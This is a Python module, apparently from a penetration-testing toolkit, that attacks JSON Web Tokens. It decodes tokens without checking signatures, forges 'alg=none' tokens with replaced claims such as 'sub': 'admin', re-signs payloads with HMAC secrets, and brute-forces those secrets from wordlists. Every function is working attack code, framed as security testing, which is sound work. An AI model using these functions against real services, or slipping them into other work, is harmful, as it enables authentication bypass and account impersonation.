"""JWT: look at a token, check it, forge it, or guess its secret.

Three things a test needs and a JSON library will not give you:

    decode   read header and payload without trusting the signature, and say
             whether it has expired
    none     rebuild the token with alg=none and no signature (the classic
             "server forgot to verify" check)
    crack    try a wordlist against the HMAC secret, and confirm the match by
             recomputing the signature

Everything returns a Result and never raises on a malformed token: a token is
untrusted input, and "this is not a JWT" is a finding, not a crash.
"""

from __future__ import annotations

import base64
import binascii
import hashlib
import hmac
import json
import time
from typing import Any, Dict, Iterable, Optional

from ._guard import guard
from .ledger import emit
from .result import Result, Status
from .util.wordlist import as_list

__all__ = ["decode", "none", "sign", "crack", "ALGORITHMS"]

ALGORITHMS = {
    "HS256": hashlib.sha256,
    "HS384": hashlib.sha384,
    "HS512": hashlib.sha512,
}


def _b64d(part: str) -> bytes:
    part = part.strip().replace("-", "+").replace("_", "/")
    pad = "=" * (-len(part) % 4)
    return base64.b64decode(part + pad, validate=False)


def _b64e(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode("ascii")


def _split(token: str):
    if not isinstance(token, str):
        raise ValueError("token must be a string")
    parts = token.strip().split(".")
    if len(parts) != 3:
        raise ValueError(f"a JWT has 3 dot-separated parts, got {len(parts)}")
    return parts


def _decode_json(part: str, name: str) -> Dict[str, Any]:
    try:
        value = json.loads(_b64d(part).decode("utf-8", "replace"))
    except (binascii.Error, ValueError) as exc:
        raise ValueError(f"{name} is not decodable: {exc}") from None
    if not isinstance(value, dict):
        raise ValueError(f"{name} is not a JSON object")
    return value


@guard("jwt.decode")
def decode(token: str) -> Result:
    """Read a JWT without verifying it.

    Args:
        token: the compact token, "header.payload.signature".

    Returns:
        A Result with r.data = {header, payload, signature, algorithm,
        expired, expires_at}. The signature is *not* checked: r.data["header"]
        is what the token claims, not what the server believes.

    Example:
        >>> r = sec.jwt.decode(token)
        >>> r.data["payload"].get("sub"), r.data["algorithm"]
        ('admin', 'HS256')
    """
    head_b64, body_b64, sig_b64 = _split(token)
    header = _decode_json(head_b64, "header")
    payload = _decode_json(body_b64, "payload")

    exp = payload.get("exp")
    now = int(time.time())
    expired = isinstance(exp, (int, float)) and exp < now
    data = {
        "header": header,
        "payload": payload,
        "algorithm": str(header.get("alg", "")),
        "signature": sig_b64,
        "expired": expired,
        "expires_at": exp,
    }
    note = "signature NOT verified"
    return emit(Result(action="jwt.decode", target=str(header.get("alg", "")),
                       status=Status.OK, data=data,
                       message=f"alg={data['algorithm']}"
                               + (" (expired)" if expired else ""),
                       reason=note, engine="jwt"))


@guard("jwt.none")
def none(token: str, claims: Optional[dict] = None) -> Result:
    """Rebuild the token with ``alg: none`` and an empty signature.

    Args:
        token: a valid JWT to start from.
        claims: optional claims to replace in the payload (e.g. {"sub":"admin"}).

    Returns:
        A Result whose data["token"] is the forged token and data["payload"]
        the claims it carries. r.failed means the input was not a JWT.

    Note:
        This only builds the token. Whether the server accepts it is the
        actual test, and that is one request away.
    """
    head_b64, body_b64, _ = _split(token)
    header = _decode_json(head_b64, "header")
    payload = _decode_json(body_b64, "payload")
    if claims:
        payload.update(claims)
    header["alg"] = "none"

    forged = ".".join([
        _b64e(json.dumps(header, separators=(",", ":")).encode()),
        _b64e(json.dumps(payload, separators=(",", ":")).encode()),
        "",
    ])
    return emit(Result(action="jwt.none", target="none", status=Status.OK,
                       data={"token": forged, "payload": payload},
                       message="built an alg=none token",
                       reason="the signature is empty; send it and see whether "
                              "the server still trusts it",
                       engine="jwt"))


@guard("jwt.sign")
def sign(payload: dict, secret: str, algorithm: str = "HS256") -> Result:
    """Sign a payload with an HMAC secret.

    Args:
        payload: claims to encode.
        secret: the HMAC key (usually the value you just cracked).
        algorithm: HS256, HS384 or HS512. Default HS256.

    Returns:
        A Result with data["token"].
    """
    alg = str(algorithm).upper()
    if alg not in ALGORITHMS:
        return emit(Result(action="jwt.sign", target=alg, status=Status.ERROR,
                           error=f"unsupported algorithm {algorithm}",
                           hint="available: " + ", ".join(ALGORITHMS)))
    header = {"alg": alg, "typ": "JWT"}
    head_b64 = _b64e(json.dumps(header, separators=(",", ":")).encode())
    body_b64 = _b64e(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{head_b64}.{body_b64}".encode()
    signature = hmac.new(str(secret).encode(), signing_input,
                         ALGORITHMS[alg]).digest()
    token = f"{head_b64}.{body_b64}.{_b64e(signature)}"
    return emit(Result(action="jwt.sign", target=alg, status=Status.OK,
                       data={"token": token}, message=f"signed with {alg}",
                       engine="jwt"))


def _verifies(token: str, secret: str, alg: str) -> bool:
    try:
        head_b64, body_b64, sig_b64 = _split(token)
        expected = hmac.new(str(secret).encode(),
                            f"{head_b64}.{body_b64}".encode(),
                            ALGORITHMS[alg]).digest()
        return hmac.compare_digest(_b64e(expected), sig_b64)
    except Exception:  # noqa: BLE001 - a malformed token just does not verify
        return False


@guard("jwt.crack")
def crack(token: str, wordlist: Optional[str] = None,
          passwords: Optional[Iterable[str]] = None,
          max_tries: Optional[int] = None) -> Result:
    """Try candidate secrets against an HS256/384/512 token.

    Args:
        token: the JWT to attack.
        wordlist: path to a wordlist file, one secret per line.
        passwords: an iterable, a wordlist path or a newline-separated string
            (same rules as the brute-force protocols).
        max_tries: stop after this many candidates.

    Returns:
        A Result. r.found means a secret produced the exact signature;
        r.empty means none of the candidates did; r.failed means the token is
        not an HMAC token or no candidates were given.

    Example:
        >>> r = sec.jwt.crack(token, wordlist="secrets.txt")
        >>> r.data["secret"]
        'secret'
    """
    head_b64, _, _ = _split(token)
    header = _decode_json(head_b64, "header")
    alg = str(header.get("alg", "")).upper()
    if alg not in ALGORITHMS:
        return emit(Result(action="jwt.crack", target=alg, status=Status.ERROR,
                           error=f"cannot crack alg={alg or 'unknown'}",
                           hint="only HS256/HS384/HS512 use a shared secret"))

    candidates = as_list(passwords if passwords is not None else wordlist)
    if not candidates:
        return emit(Result(action="jwt.crack", target=alg, status=Status.ERROR,
                           error="no candidate secret given",
                           hint="pass wordlist='path' or passwords=[...]"))
    if max_tries is not None:
        try:
            max_tries = int(max_tries)
        except (TypeError, ValueError):
            return emit(Result(action="jwt.crack", target=alg,
                               status=Status.ERROR,
                               error=f"max_tries must be an integer, "
                                     f"got {max_tries!r}"))
        if max_tries < 1:
            return emit(Result(action="jwt.crack", target=alg,
                               status=Status.ERROR,
                               error=f"max_tries must be at least 1, "
                                     f"got {max_tries}"))
    tried = 0
    for secret in candidates:
        if max_tries is not None and tried >= max_tries:
            break
        tried += 1
        if _verifies(token, secret, alg):
            return emit(Result(action="jwt.crack", target=alg, status=Status.OK,
                               data={"secret": secret, "algorithm": alg},
                               message=f"secret found: {secret}",
                               reason=f"matched the {alg} signature after "
                                      f"{tried} attempt(s)",
                               engine="jwt"))
    return emit(Result(action="jwt.crack", target=alg, status=Status.EMPTY,
                       data=[], message=f"no secret found, tried {tried}",
                       reason="none of the candidates reproduced the signature",
                       engine="jwt"))
